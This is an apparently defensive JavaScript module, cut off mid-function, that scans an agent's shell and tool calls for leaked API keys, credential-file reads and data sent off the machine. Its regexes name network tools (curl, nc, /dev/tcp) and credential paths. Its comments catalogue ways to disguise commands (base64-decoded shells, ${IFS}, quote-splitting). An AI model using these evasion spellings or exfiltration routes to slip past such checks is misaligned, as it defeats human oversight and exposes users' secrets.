const FILLER = /example|placeholder|redacted|dummy|change[_-]?me|replace[_-]?me|your|api|key|token|secret|here|goes|([x0*])\1{5,}/gi;
// A documentation stand-in: a word such as EXAMPLE or YOUR_API_KEY, or x, 0 or * over and over, and little else. A word added
// to a real key does not turn it into one: what is left without the filler has to be short.
function isPlaceholder(token, prefix) {
  const key = token.startsWith("-----BEGIN");
  const body = key ? token.replace(/-----(?:BEGIN|END)[^-]*-----/g, "").replace(/\\[rn]/g, "") : token.slice(prefix.length);
  const left = body.replace(FILLER, "").replace(/[^A-Za-z0-9]/g, "").length;
  if (/^sk-[a-z]+(-[a-z]+)+$/.test(token) && !/^sk-(ant|proj|svcacct|admin)-/.test(token)) return true; // words with hyphens, "sk-learn-..."
  if (key && (left < 16 || (left < 40 && /\.{3}|\u2026/.test(body)))) return true;
  return left <= 20 && (PLACEHOLDER_WORD.test(body) || /([x0*])\1{5,}/i.test(body));
}
/** The key-shaped secrets in a text, placeholders left out. `value` is the secret itself: compare it, never print it.
 *  @param {unknown} text @returns {{ value: string, what: string, inFiles: boolean }[]} */
export function secretTokens(text) {
  const source = String(text ?? ""); const found = new Map();
  for (const shape of KEY_SHAPES) if (shape !== HEX_KEY) for (const [value] of source.matchAll(shape)) {
    const [pattern, kind, inFiles] = TOKEN_KINDS.find(([start]) => start.test(value)) ?? [/^/, "a key", false];
    const prefix = pattern.exec(value)?.[0] ?? "";
    if (!found.has(value) && !isPlaceholder(value, prefix)) found.set(value, { value, what: prefix && !prefix.startsWith("-----") ? `${kind} (${prefix}…)` : kind, inFiles });
  }
  return [...found.values()];
}

/** Any key-shaped string that is not a placeholder. A bare 64-digit hex number counts here only: it is as often a transaction hash.
 *  @param {unknown} text */
export const hasKey = text => { HEX_KEY.lastIndex = 0; return HEX_KEY.test(String(text ?? "")) || secretTokens(text).length > 0; };

// .e*, .en? and .[e]nv open .env as well.
function globsEnv(path) {
  const name = String(path).split(/[\\/]/).pop() ?? "";
  if (!/^\.|^\[/.test(name)) return false;
  try { const shape = new RegExp(`^${name.replace(/[.+^${}()|\\]/g, "\\$&").replace(/\*/g, ".*").replace(/\?/g, ".")}$`); return [".env", ".env.local", ".env.production"].some(file => shape.test(file)); } catch { return false; }
}
/** A file that holds credentials: .env and its variants, SSH and TLS keys, cloud, npm, git and database logins. Templates such as
 *  .env.example and public keys are not. @param {unknown} path */
export function isCredentialFile(path) {
  const plain = String(path ?? "").trim().replace(/^["']|["']$/g, "");
  if (/\.(example|sample|template|dist|pub)$/i.test(plain)) return false;
  if (/[*?[]/.test(plain) && (globsEnv(plain) || /(^|[\\/])\.(ssh|gnupg)[\\/][^\\/]*$/i.test(plain))) return true;
  return SECRET_ACCESS.test(plain) || /(^|[\\/:])(\.env\.[\w.-]+|id_dsa|\.pypirc|\.vault-token|credentials\.json)$/i.test(plain);
}
const isCredentialFolder = path => /(^|[\\/])\.(ssh|aws|gnupg|kube)[\\/]?$/i.test(String(path));
const fileName = path => String(path).replace(/[\\/]+$/, "").split(/[\\/:]/).pop();

const SENDER = /^(curl|wget|nc|ncat|netcat|socat|scp|sftp|rsync|rclone|ftp|telnet|ssh|https?|httpie|xh|iwr|irm|invoke-webrequest|invoke-restmethod|mail|mailx|mutt|neomutt|sendmail|msmtp|swaks|gsutil|azcopy|s3cmd|dig|nslookup|host|drill|ping|resolve-dnsname)$/;
const GIT_SENDER = /^(push|clone|fetch|pull|remote|ls-remote|submodule|commit|tag|notes|config|send-email)$/;
const COPIER = /^(scp|sftp|rsync|rclone|aws|gsutil|gcloud|azcopy|s3cmd)$/;
const COPIER_VALUE = /^-[iFoclPSJeTf]$|^--(exclude|exclude-from|include|include-from|filter|rsh|files-from|password-file|profile|region|config|endpoint-url)$/;
const FILE_READER = /^(cat|tac|head|tail|type|gc|get-content|less|more|nl|sed|awk|gawk|grep|egrep|rg|cut|sort|strings|jq|base64|base32|xxd|od|hexdump|gzip|bzip2|xz|zstd|zip|tar|7z|openssl|gpg|dd|paste|bat|rev|uniq|diff|comm|perl|column|fold|fmt|expand)$/;
// process.env or os.environ as a whole, not one variable of it, and not the environment handed to a child process.
const WHOLE_ENV = /(?<!\benv["']?\s*[:=]\s*\{?\s*(?:\.{3})?)(?:\bprocess\.env\b(?!\s*[.[?])|\bos\.environ\b(?!\s*[.[]))/;
const ONLY_FACTS = /^(wc|md5sum|sha\d+sum|shasum|cksum|b2sum|get-filehash)$/; // says something about a file, not what is in it
const CODE_RUNNER = /^(python[\d.]*|py|node|deno|bun|ruby|perl|php)$/;
const CODE_READS = /\bopen\s*\(|readFile|read_text|read_bytes|File\.(read|open)|file_get_contents|createReadStream/;
const PS_READ = /\(\s*((?:get-content|gc|cat|type|get-item|gi)\s[^()]*|\[(?:system\.)?io\.file\]::(?:read\w+|openread)\([^()]*\))/gi;

// Does this program send what it is given off the machine? `words` are its arguments.
function sendsOut(program, words, segment) {
  const first = words.filter(word => !word.startsWith("-"));
  if (program === "git") { const at = words.findIndex((word, index) => !word.startsWith("-") && !/^-[Cc]$/.test(words[index - 1] ?? "")); return GIT_SENDER.test(words[at] ?? ""); }
  // gh secret set and gh auth login are where a secret belongs.
  if (program === "gh" || program === "glab") return !/^(auth|secret|variable|config|alias|completion|help|version)$/.test(first[0] ?? "");
  if (program === "aws") return first.some(word => /^s3(api)?$/.test(word));
  if (program === "gcloud" || program === "az") return first.includes("storage");
  if (program === "openssl") return first[0] === "s_client";
  return SENDER.test(program) || /\/dev\/(tcp|udp)\//.test(segment);
}
// `< file` outside quotes.
const inputFiles = segment => [...segment.replace(/(<\s*)?("[^"]*"|'[^']*')/g, (match, redirect) => (redirect ? match : "''")).matchAll(/(?<![<\d&])<\s*(?![<(&])["']?([^\s"'<>|;&)]+)/g)].map(match => match[1]);

// What one simple command prints of a credential file or of the environment, or null.
function readsSecret({ program, words, text }) {
  if (/^(env|printenv|set|export)$/.test(program) && !words.length) return "the whole environment";
  if (/^(echo|printf|write-output)$/.test(program)) return shellSubstitutions(text).map(commandReads).find(Boolean) ?? null;
  if (/^(get-childitem|gci|dir|ls)$/.test(program) && /^env:/i.test(words[0] ?? "")) return "the whole environment";
  const given = inputFiles(text).find(isCredentialFile);
  if (given && !ONLY_FACTS.test(program)) return `the contents of ${fileName(given)}`;
  if (!FILE_READER.test(program) || (/^(e?grep|rg)$/.test(program) && words.some(word => /^-[a-z]*[clqL]/.test(word)))) return null;
  const file = words.find(word => isCredentialFile(word.replace(/^(if|--?[\w-]+)=/, "")) || (/^(tar|zip|7z)$/.test(program) && isCredentialFolder(word)));
  return file ? `the contents of ${fileName(file.replace(/^(if|--?[\w-]+)=/, ""))}` : null;
}
// The credential file a sending command takes with it, or null. A key it only logs in with (-i, --key, --cert) is not sent.
function attaches({ program, words, text }) {
  const inner = shellSubstitutions(text).map(source => commandReads(source)).find(Boolean) ?? [...text.matchAll(PS_READ)].map(match => {
    const path = /::/.test(match[1]) ? /["']([^"']+)["']/.exec(match[1])?.[1] : shellTokens(match[1]).slice(1).find(isCredentialFile);
    return path && isCredentialFile(path) ? `the contents of ${fileName(path)}` : null;
  }).find(Boolean);
  if (inner) return inner;
  const named = path => isCredentialFile(path) || (COPIER.test(program) && isCredentialFolder(path));
  let files = inputFiles(text);
  if (/^(ssh|git)$/.test(program)) { /* standard input only */ }
  else if (COPIER.test(program)) files.push(...words.filter((word, at) => !word.startsWith("-") && !COPIER_VALUE.test(words[at - 1] ?? "")).slice(0, -1).filter(word => !/^[^\s/\\]{2,}:/.test(word)));
  else if (/^(nc|ncat|netcat|socat|ftp|gh|glab|az|mail|mailx|mutt|neomutt|swaks)$/.test(program)) files.push(...words.filter((_, at) => !/^--ssl/.test(words[at - 1] ?? "")).map(word => word.replace(/^(--?[\w-]+=|file:)/i, "").replace(/^[\w.-]*=?@/, "")));
  else {
    // curl -d @f, -F name=@f;type=x, --data=@f, name@f (httpie, --data-urlencode); -T f; wget --post-file=f; iwr -InFile f.
    for (const [at, word] of words.entries()) {
      const mark = word.includes("://") ? null : /^(?:-[dF]|--[\w-]+=)?[^@<\s]*[@<]([^;,]+)/.exec(word);
      if (mark) files.push(mark[1]);
      if (/^(-T|--upload-file|--post-file|--body-file|-infile)$/i.test(words[at - 1] ?? "")) files.push(word);
      const glued = /^(?:-T|--(?:upload|post|body)-file=)(.+)/.exec(word);
      if (glued) files.push(glued[1]);
    }
  }
  const file = files.find(named);
  return file ? `the contents of ${fileName(file)}` : null;
}
function commandReads(source) {
  const text = source.trim();
  if (/^<\s*\S/.test(text)) { const file = inputFiles(text).find(isCredentialFile); return file ? `the contents of ${fileName(file)}` : null; }
  return pipelines(text).map(line => (line.some(part => ONLY_FACTS.test(part.program)) ? null : line.map(readsSecret).find(Boolean))).find(Boolean) ?? null;
}
// Simple commands, grouped by the pipes between them.
function pipelines(source) {
  const out = [[]];
  for (const { text, op } of commandParts(source, true)) {
    const { program, rest } = invocation(text);
    out[out.length - 1].push({ text, program, rest, words: shellTokens(rest) });
    if (op !== "|") out.push([]);
  }
  return out.filter(line => line.length);
}
/** The secret a command line sends over the network or puts into git, in words ("a GitHub token (ghp_…)"), or null.
 *  @param {unknown} command @returns {string | null} */
export function shellSecretSend(command, depth = 0) {
  const { rest, bodies } = heredocs(String(command ?? ""));
  const sends = part => sendsOut(part.program, part.words, part.text);
  for (const line of pipelines(rest)) for (const [at, part] of line.entries()) {
    if (sends(part)) {
      const token = line.slice(0, at + 1).flatMap(item => secretTokens(item.text))[0];
      if (token) return token.what;
      const facts = line.slice(0, at).reduce((last, item, index) => (ONLY_FACTS.test(item.program) ? index : last), -1);
      const read = line.slice(facts + 1, at).map(readsSecret).find(Boolean) ?? attaches(part);
      if (read) return read;
    } else if (CODE_RUNNER.test(part.program)) {
      const from = part.words.findIndex(word => /^(-c|-e|-p|-r|--eval|--print)$/.test(word));
      const code = from < 0 ? "" : part.words.slice(from + 1).join(" ");
      if (!CODE_NETWORK.test(code) && !/\bfetch\s*\(/.test(code)) continue;
      if (WHOLE_ENV.test(code)) return "the whole environment";
      const file = CODE_READS.test(code) ? [...code.matchAll(/["'`]([^"'`\s]+)["'`]/g)].map(match => match[1]).find(isCredentialFile) : null;
      const what = secretTokens(code)[0]?.what ?? (file ? `the contents of ${fileName(file)}` : null);
      if (what) return what;
    }
  }
  if (/\.(?:Upload(?:File|String|Data|Values)|PostAsync|PutAsync)(?:Async|TaskAsync)?\s*\(/i.test(rest)) { const file = [...rest.matchAll(/["']([^"'\s]+)["']/g)].map(match => match[1]).find(isCredentialFile); if (file) return `the contents of ${fileName(file)}`; }
  for (const { line, body } of bodies) if (pipelines(line).flat().some(sends)) { const token = secretTokens(body)[0]; if (token) return token.what; }
  if (depth === 0) for (const { command: inner } of allReadings(command).commands) { const found = shellSecretSend(inner, depth + 1); if (found) return found; }
  return null;
}

// Tools whose name says that what they are given leaves the machine. `post` is not `postgres`.
const OUTWARD_TOOL = /slack|discord|(^|[^a-z])teams|telegram|whatsapp|twilio|(^|[^a-z])sms|mail|outlook|sendgrid|git(hub|lab|ea)|bitbucket|devops|jira|linear|asana|trello|notion|confluence|zendesk|intercom|hubspot|salesforce|sentry|gist|pastebin|drive|dropbox|https?|fetch|request|curl|webhook|brows|playwright|puppeteer|web|upload|publish|send|post(?!gres)|comment|issue|message|tweet/i;
// The arguments of a tool that are neither a command line nor the text of a local file: those have checks of their own.
function otherText(tool, args) {
  if (!isMcpTool(tool)) return scanText(args);
  const { files, commands } = mcpFields(tool, args);
  const written = files.some(file => file.added && file.action !== "read" && file.action !== "send");
  return fieldsOf(args).filter(([key]) => { const field = plainKey(key);
    return !(commands.length && (COMMAND_FIELD.test(field) || COMMAND_LIST_FIELD.test(field) || ARGS_FIELD.test(field))) && !(written && (WHOLE_TEXT.test(field) || NEW_TEXT.test(field) || OLD_TEXT.test(field))); })
    .map(([, value]) => String(value ?? "")).join("\n");
}
// What an MCP call names that could be a file: its paths and command lines, and any other value that is a single word.
const fileMentions = (tool, args) => { const { files, commands } = mcpFields(tool, args);
  return [...files.flatMap(file => [file.path, file.to ?? ""]), ...commands.map(item => item.line), ...fieldsOf(args).map(([, value]) => String(value ?? "")).filter(value => !/\s/.test(value.trim()))]
    .filter(value => !/\.env\.(example|sample|template|dist)$/i.test(value.trim())).join("\n"); };
/** The secret this call would send off the machine, or null. `sure` is false for an MCP server that may be local: nobody can tell from
 *  the call where it takes the text. @param {{ tool?: string, args?: unknown, network?: boolean }} [call]
 *  @returns {{ what: string, sure: boolean } | null} */
export function secretSend({ tool = "", args, network } = {}) {
  const name = String(tool ?? ""); const mcp = isMcpTool(name);
  const command = mcp ? null : shellCommand(name, args);
  for (const line of command !== null ? [command] : mcp ? mcpFields(name, args).commands.map(item => item.line) : []) { const what = shellSecretSend(line); if (what) return { what, sure: true }; }
  if (mcp) { const file = mcpFields(name, args).files.find(item => item.action === "send" && isCredentialFile(item.path)); if (file) return { what: `the contents of ${fileName(file.path)}`, sure: true }; }
  const outward = network === true || (mcp ? OUTWARD_TOOL.test(name) || mcpFields(name, args).addresses.length > 0 : command === null && !FILE_WRITE_TOOL.test(name) && (NETWORK_TOOL.test(name) || OUTWARD_TOOL.test(name)));
  if (!outward && !mcp) return null;
  const token = secretTokens(otherText(name, args))[0];
  return token ? { what: token.what, sure: outward } : null;
}

const WRITES_TEXT = /^(echo|printf|write-output|tee|sed|perl|set-content|add-content|out-file|new-item|ni|sc)$/;
function shellSecretWrite(command, allow, depth = 0) {
  const { rest, bodies } = heredocs(command);
  const place = paths => paths.find(path => !isCredentialFile(path) && !allow.some(open => inFolder(flatPath(path), open)));
  const powershell = segment => { // Set-Content -Path f -Value x, "x" | Out-File f
    const { program, rest: tail } = invocation(segment);
    if (!/^(set-content|add-content|out-file|new-item|ni|sc)$/.test(program)) return [];
    const words = shellTokens(tail); const flag = words.findIndex(word => /^-(literal|file)?path$/i.test(word));
    return [words[flag >= 0 ? flag + 1 : words.findIndex((word, at) => !word.startsWith("-") && !/^-/.test(words[at - 1] ?? ""))]].filter(Boolean);
  };
  const targets = text => commandSegments(text, true).flatMap(segment => [...powershell(segment), ...(/^(set-content|add-content|out-file|new-item|ni|sc)$/.test(invocation(segment).program) ? [] : shellWrites(segment))]);
  const check = (text, line) => { const token = secretTokens(text).find(item => item.inFiles); const path = token ? place(targets(line)) : null; return path ? { path, what: token.what } : null; };
  for (const line of pipelines(rest)) {
    const found = check(line.filter(part => WRITES_TEXT.test(part.program) || /^["'@]/.test(part.text)).map(part => (/^["'@]/.test(part.text) ? part.text : part.rest)).join("\n"), line.map(part => part.text).join("\n"));
    if (found) return found;
  }
  for (const { line, body } of bodies) { const found = check(body, line); if (found) return found; }
  if (depth < 4) for (const inner of nestedCommands(rest)) { const found = shellSecretWrite(inner, allow, depth + 1); if (found) return found; }
  return null;
}
/** The token this call writes into a file that is not a place for secrets, and the file, or null. A token the replaced text already
 *  had is not new. `allow`: files and folders that may hold one, such as test fixtures.
 *  @param {{ tool?: string, args?: unknown }} [call] @param {{ allow?: string[] }} [rule] @returns {{ path: string, what: string, value?: string } | null} */
export function secretWrite({ tool = "", args } = {}, { allow = [] } = {}) {
  const name = String(tool ?? ""); let changes = [];
  if (isMcpTool(name)) {
    const { files, commands } = mcpFields(name, args);
    for (const { line } of commands) { const found = shellSecretWrite(line, allow); if (found) return found; }
    changes = files.filter(file => file.action !== "read" && file.action !== "send").map(file => ({ path: file.path, added: file.added, removed: file.removed }));
  } else if (shellCommand(name, args) !== null) return shellSecretWrite(shellCommand(name, args), allow);
  else if (FILE_WRITE_TOOL.test(name)) {
    const fields = fieldsOf(args).filter(([, value]) => typeof value === "string");
    const text = pattern => fields.filter(([key]) => pattern.test(plainKey(key))).map(([, value]) => value).join("\n");
    const patch = fields.map(([, value]) => value).find(value => /^\*\*\* Begin Patch/m.test(value));
    if (patch) for (const part of patch.split(/^(?=\*\*\* (?:Update|Add|Delete) File:)/m)) {
      const path = /^\*\*\* (?:Update|Add) File:\s*(.+?)\s*$/m.exec(part)?.[1]; const lines = mark => part.split(/\r?\n/).filter(line => line.startsWith(mark)).join("\n");
      if (path) changes.push({ path, added: lines("+"), removed: lines("-") });
    } else changes = [{ path: fields.find(([key]) => PATH_KEY.test(plainKey(key)))?.[1] ?? "", added: `${text(WHOLE_TEXT)}\n${text(NEW_TEXT)}`, removed: text(OLD_TEXT) }];
  }
  for (const { path, added, removed } of changes) {
    if (!path || isCredentialFile(path) || allow.some(open => inFolder(flatPath(path), open))) continue;
    const token = secretTokens(added).find(item => item.inFiles && !String(removed ?? "").includes(item.value));
    if (token) return { path, what: token.what, value: token.value };
  }
  return null;
}

// ---------- commands in disguise ----------
// The same command can be spelled so that no pattern sees it: r''m, a=rm; $a, ${IFS}, bash -c "...", python -c "os.system('...')", a
// base64 text that is decoded into a shell. commandReadings undoes the spellings that can be undone from the text alone, and every
// rule then runs over each reading. Text that is decoded or downloaded and run cannot be judged: it is a question for a person.
// A program that hides something inside itself, and text a program puts together at run time, are not seen.
const FETCHER = /^(curl|wget|iwr|irm|invoke-webrequest|invoke-restmethod)$/;
const SHELL_RUNNER = /^((ba|z|da|k|a)?sh|source|\.|eval|powershell|pwsh|iex|invoke-expression)$/;
const HIDDEN_WHY = { decodes: "runs text that it decodes first, so what it does cannot be read", downloads: "runs a script straight from the internet", layers: "wraps commands in more layers than the guard reads" };
const MAX_READINGS = 60;

// Simple commands with the operator after each. Unlike commandParts, $(...), <(...) and (...) stay inside their command.
function wholeParts(source) {
  const out = []; let cur = ""; let quote = null; let depth = 0;
  const cut = op => { if (cur.trim()) out.push({ text: cur.trim(), op }); cur = ""; };
  for (let i = 0; i < source.length; i++) {
    const ch = source[i];
    if (ch === "\\" && quote !== "'" && i + 1 < source.length) { cur += ch + source[++i]; continue; }
    if (quote) { cur += ch; if (ch === quote) quote = null; continue; }
    if (ch === "'" || ch === '"') { quote = ch; cur += ch; continue; }
    if (ch === "`") { const end = source.indexOf("`", i + 1); if (end > i) { cur += source.slice(i, end + 1); i = end; continue; } }
    if (ch === "(") depth++; else if (ch === ")") depth = Math.max(0, depth - 1);
    if (depth) { cur += ch; continue; }
    const two = source.slice(i, i + 2);
    if (two === "&&" || two === "||") { cut(two); i++; continue; }
    if (ch === "&" && !/[<>]$/.test(cur) && source[i + 1] !== ">") { cut(ch); continue; }
    if (ch === ";" || ch === "\n" || (ch === "|" && !/>$/.test(cur))) { cut(ch); continue; }
    cur += ch;
  }
  cut("");
  return out;
}
function wholePipelines(source) {
  const out = [[]];
  for (const { text, op } of wholeParts(source)) {
    const { program, rest, own } = invocation(text);
    out[out.length - 1].push({ text, program, rest, own, op, words: shellTokens(rest) });
    if (op !== "|") out.push([]);
  }
  return out.filter(line => line.length);
}
const joinParts = parts => parts.map(({ text, op }) => text + (op === "\n" ? op : op ? ` ${op} ` : "")).join("");

const readable = text => (text && !/[\u0000-\u0008\u000e-\u001f\ufffd]/.test(text) ? text : null);
function fromBytes(binary) {
  if (/^(?:[\s\S]\0)+$/.test(binary)) return readable(binary.replace(/\0/g, "")); // UTF-16, as PowerShell writes it
  try { return readable(new TextDecoder().decode(Uint8Array.from(binary, char => char.charCodeAt(0)))); } catch { return null; }
}
const fromBase64 = text => { try { return fromBytes(atob(String(text).replace(/\s+/g, "").replace(/-/g, "+").replace(/_/g, "/"))); } catch { return null; } };
const fromHex = text => { const digits = String(text).replace(/\s+|\\x|0x/gi, ""); return /^(?:[0-9a-f]{2})+$/i.test(digits) ? fromBytes(digits.replace(/../g, pair => String.fromCharCode(parseInt(pair, 16)))) : null; };
const unescaped = text => String(text).replace(/\\(?:x([0-9a-f]{1,2})|u([0-9a-f]{4})|([0-7]{1,3})|([nrt\\'"]))/gi, (_, hex, wide, octal, plain) =>
  (hex || wide ? String.fromCharCode(parseInt(hex ?? wide, 16)) : octal ? String.fromCharCode(parseInt(octal, 8)) : { n: "\n", r: "\r", t: "\t" }[plain] ?? plain));

// The same command line with its words put back together and the variables it sets itself filled in.
function respelled(source) {
  const vars = new Map();
  const text = source.replace(/\$\{IFS\}|\$IFS(?!\w)/g, " ")
    .replace(/\$'((?:[^'\\]|\\.)*)'/g, (_, inner) => { const plain = unescaped(inner); return /^[\w./-]+$/.test(plain) ? plain : `'${plain}'`; })
    .replace(/(?<=[\w./-])(?:''|"")(?=[\w./-])/g, "").replace(/(?<=[\w./-])(["'])([\w./-]+)\1/g, "$2").replace(/(?<=^|\s)(["'])([\w./-]+)\1(?=[\w./-])/g, "$2")
    .replace(/(?<=[A-Za-z])`(?=[A-Za-z])/g, "");
  const parts = wholeParts(text).map(({ text: raw, op }) => {
    let segment = recall(raw, vars);
    const captured = /^(?:(?:export|declare|local|readonly)\s+)?([A-Za-z_]\w*)=("?)(\$\([\s\S]*\)|`[^`]*`)\2$/.exec(segment);
    const read = /^\$([A-Za-z_]\w*)\s*=(?!=)\s*((?:get-content|gc|cat|type|\[(?!(?:System\.)?IO\.Path\]))[\s\S]*)$/i.exec(segment);
    if (captured) vars.set(captured[1].toLowerCase(), captured[3]); else if (read) vars.set(read[1].toLowerCase(), `(${read[2]})`); else remember(segment, vars);
    segment = segment.replace(/^(["'])([\w.-]+)\1(?=\s|$)/, "$2").replace(/^(?:\\?[A-Za-z])+(?=\s|$)/, word => word.replace(/\\/g, ""));
    if (/^cmd\b/i.test(segment)) segment = segment.replace(/\^(?=\w)/g, "");
    return { op, text: segment.replace(/^git((?:\s+(?:-[cC]\s+\S+|--(?:git-dir|work-tree|namespace)(?:=|\s+)\S+|--no-pager|--paginate|-P))+)(?=\s)/, "git") };
  });
  const out = joinParts(parts); const bare = value => value.replace(/[\s&]+/g, "");
  return bare(out) === bare(source) ? null : out;
}

// The code an interpreter gets on its command line (python -c, node -e, perl -e, php -r), or null.
function inlineCode({ program, words }) {
  if (!CODE_RUNNER.test(program)) return null;
  if (/^(deno|bun)$/.test(program) && words[0] === "eval") return words.slice(1).find(word => !word.startsWith("-")) ?? null;
  const python = /^py/.test(program);
  const flag = python ? /^-[a-zA-Z]*c$/ : /^(perl|ruby)$/.test(program) ? /^-[a-zA-Z0-9]*[eE]$/ : program === "php" ? /^(-r|--run)$/ : /^(-e|-p|-pe|--eval|--print)$/;
  for (const [at, word] of words.entries()) {
    if (flag.test(word)) return words[at + 1] ?? null;
    const glued = python ? /^-c([\s\S]+)/.exec(word) : /^--(?:eval|print)=([\s\S]+)/.exec(word);
    if (glued) return glued[1];
    if (!word.startsWith("-") && !/^-[A-Za-z]$|^--/.test(words[at - 1] ?? "")) return null; // a script file: what follows is for it
  }
  return null;
}
// An interpreter or shell with no script and no code of its own runs what it reads.
const runsInput = ({ program, words }) => {
  const own = words.slice(0, words.findIndex(word => /^</.test(word)) >= 0 ? words.findIndex(word => /^</.test(word)) : undefined);
  if (/^(source|\.|eval)$/.test(program)) return false;
  if (SHELL_RUNNER.test(program)) return own.includes("-s") || (!own.some(word => /^-\w*c$|^-(command|file|e\w*)$/i.test(word)) && own.every(word => word.startsWith("-")));
  return CODE_RUNNER.test(program) && own.every(word => word === "-" || (word.startsWith("-") && !/^(-c|-e|-p|-r|-m|-v|-V|-h|--\w+)/.test(word)));
};

const CODE_DECODE = /\b(b64decode|standard_b64decode|urlsafe_b64decode|decodebytes|atob|decode64|base64_decode|decode_base64|fromhex|unhexlify|FromBase64String|Buffer\.from)\s*\(\s*b?(["'`])([A-Za-z0-9+/=_\s-]{4,})\2(?:\s*,\s*["'`](\w+)["'`])?/g;
const CODE_DECODES = /\b(b64decode|\w+_b64decode|decodebytes|atob|decode64|base64_decode|decode_base64|fromhex|unhexlify|FromBase64String)\s*\(|\bBuffer\.from\s*\([^)]*["'`](base64|hex)["'`]/;
const CODE_RUNS = /\b(eval|exec|execSync|execFile\w*|spawn\w*|system|popen|Popen|Function|runIn\w+Context|shell_exec|passthru)\s*\(/;
const CODE_SHELL = /\b(?:system|popen|exec|execSync|execFile(?:Sync)?|spawn(?:Sync)?|run|call|check_output|check_call|Popen|shell_exec|passthru|getoutput|getstatusoutput)\s*\(?\s*(?:[bfr]{0,2}(["'`])((?:\\[\s\S]|(?!\1)[\s\S])*)\1(?:\s*,\s*\[([^\]]*)\])?|\[([^\]]*)\])/g;
const codeWords = list => [...list.matchAll(/(["'`])((?:\\[\s\S]|(?!\1)[\s\S])*)\1/g)].map(match => match[2]);
const asWord = word => (/^[\w@%+=:,./~*-]+$/.test(word) ? word : `"${word.replace(/"/g, "'")}"`);
// Code as an argument again, so that the same readers can take it. Only read, never run: the quotes inside may change.
const codeLine = (program, code) => `${/^py/.test(program) ? "python3 -c" : program === "php" ? "php -r" : `${program} -e`} "${code.replace(/["`]/g, "'").replace(/\\/g, "/").replace(/\$\(/g, "$ (")}"`;

function codeReadings(program, code) {
  const commands = []; let hidden = null;
  for (const [, , text, list, argv] of code.matchAll(CODE_SHELL)) commands.push(argv !== undefined ? codeWords(argv).map(asWord).join(" ") : [unescaped(text), ...codeWords(list ?? "").map(asWord)].join(" "));
  if (/^(perl|ruby|php)$/.test(program)) for (const [, list] of code.matchAll(/\b(?:system|exec|spawn)\s*\(?\s*((?:"[^"]*"|'[^']*')(?:\s*,\s*(?:"[^"]*"|'[^']*'))+)/g)) commands.push(codeWords(list).map(asWord).join(" "));
  if (/^(perl|ruby|php)$/.test(program)) for (const [, shell] of code.matchAll(/`([^`]+)`/g)) commands.push(shell);
  if (CODE_RUNS.test(code) && CODE_DECODES.test(code)) {
    hidden = "decodes";
    for (const [, name, , text, encoding] of code.matchAll(CODE_DECODE)) { const plain = /hex/i.test(`${name} ${encoding ?? ""}`) ? fromHex(text) : fromBase64(text); if (plain) commands.push(plain, codeLine(program, plain)); }
  } else if (/(?<![.\w])(eval|exec)\s*\(/.test(code) && /\burlopen\s*\(|\brequests\.get\s*\(|\bfetch\s*\(|\bhttps?\.get\s*\(/.test(code)) hidden = "downloads";
  return { commands, hidden };
}

// What the commands of a pipe print, as far as the text says it: { text, how }. `how` says why it cannot be read.
function printedBy(line) {
  let now = { text: null, how: null };
  for (const { program, words, text } of line) {
    const here = /(?<!<)<<<\s*([\s\S]+)$/.exec(text); const literal = /^(["'])([\s\S]*)\1$/.exec(text);
    if (here) now = { text: shellTokens(here[1])[0] ?? null, how: null };
    const files = words.filter((word, at) => !word.startsWith("-") && !word.startsWith("<") && !/^</.test(words[at - 1] ?? ""));
    const flag = pattern => words.some(word => pattern.test(word));
    const decode = with_ => { now = { text: now.text !== null && (here || !files.length || program === "openssl") ? with_(now.text) : null, how: "decodes" }; };
    if (literal || /^\(?\s*\[(?:system\.)?(?:text\.|convert\])/i.test(text)) now = powershellText(text);
    else if (/^(echo|printf|write-output)$/.test(program)) { const said = words.filter((word, at) => at > 0 || !/^-[neE]+$/.test(word)).join(" "); now = { text: /\\(x|u|[0-7])/i.test(said) ? unescaped(said) : said, how: /\\(x|u|[0-7]{3})/i.test(said) ? "decodes" : null }; }
    else if (FETCHER.test(program)) now = { text: null, how: "downloads" };
    else if (/^base(64|32)$/.test(program) && flag(/^(-\w*[dD]\w*|--decode)$/)) decode(program === "base64" ? fromBase64 : () => null);
    else if (program === "openssl" && flag(/^-d$/)) decode(fromBase64);
    else if (program === "xxd" && flag(/^-\w*r/)) decode(fromHex);
    else if (program === "rev") decode(text_ => [...text_].reverse().join(""));
    else if (/^(tr|uudecode|gunzip|zcat|gpg)$/.test(program)) decode(() => null);
    else if (!(program === "cat" && !files.length) && !here && !/^(sudo|tee)$/.test(program)) now = { text: null, how: now.how };
  }
  return now;
}
// The text of a PowerShell expression: a string, 'a' + 'b', a decoded string, a download.
function powershellText(source) {
  const encoded = /FromBase64String\(\s*(["'])([A-Za-z0-9+/=\s]+)\1/i.exec(source);
  if (encoded || /FromBase64String/i.test(source)) return { text: encoded ? fromBase64(encoded[2]) : null, how: "decodes" };
  if (/\.Download(String|Data|File)|(^|[\s(|])(iwr|irm|curl|wget|invoke-webrequest|invoke-restmethod)\s/i.test(source)) return { text: null, how: "downloads" };
  let text = source.trim(); let glued = false;
  for (let step = 0; step < 50; step++) {
    const next = text.replace(/^\(([\s\S]*)\)$/, "$1").trim().replace(/(["'])([^"']*)\1\s*\+\s*(["'])([^"']*)\3/, (_, open, left, __, right) => { glued = true; return `${open}${left}${right}${open}`; });
    if (next === text) break;
    text = next;
  }
  const literal = /^(["'])([\s\S]*)\1$/.exec(text);
  return { text: literal ? literal[2] : null, how: glued && !literal ? "decodes" : null };
}

/** What else a command line amounts to: the commands inside it and the same line without its disguise. `captured`: the output goes into
 *  another command ($(...)) and is not shown. `hidden`: why a part of it cannot be read, or null.
 *  @param {unknown} source @returns {{ commands: { command: string, captured: boolean }[], hidden: string | null }} */
export function commandReadings(source) {
  const text = String(source ?? ""); const { rest, scripts, bodies } = heredocs(text);
  const found = new Map(); let hidden = null; let before = "";
  const add = (command, captured = false) => { const plain = String(command ?? "").trim(); if (plain && plain !== text.trim() && !found.has(before + plain)) found.set(before + plain, captured); };
  const take = ({ text: plain, how }, as = value => value) => { hidden ??= how; if (plain) add(as(plain)); };
  const made = new Map(); const baseName = path => String(path).split(/[\\/]/).pop();
  const code = (program, source_) => { const read = codeReadings(program, source_); hidden ??= read.hidden; read.commands.forEach(command => add(command)); };
  for (const line of wholePipelines(rest)) {
    for (const [at, part] of line.entries()) {
      const { program, text: segment, rest: tail } = part;
      const script = SHELL_RUNNER.test(program) || CODE_RUNNER.test(program) ? part.words.find(word => !word.startsWith("-")) : program;
      if (script && made.has(baseName(script))) hidden ??= made.get(baseName(script));
      if (FETCHER.test(program)) for (const [index, word] of part.words.entries()) {
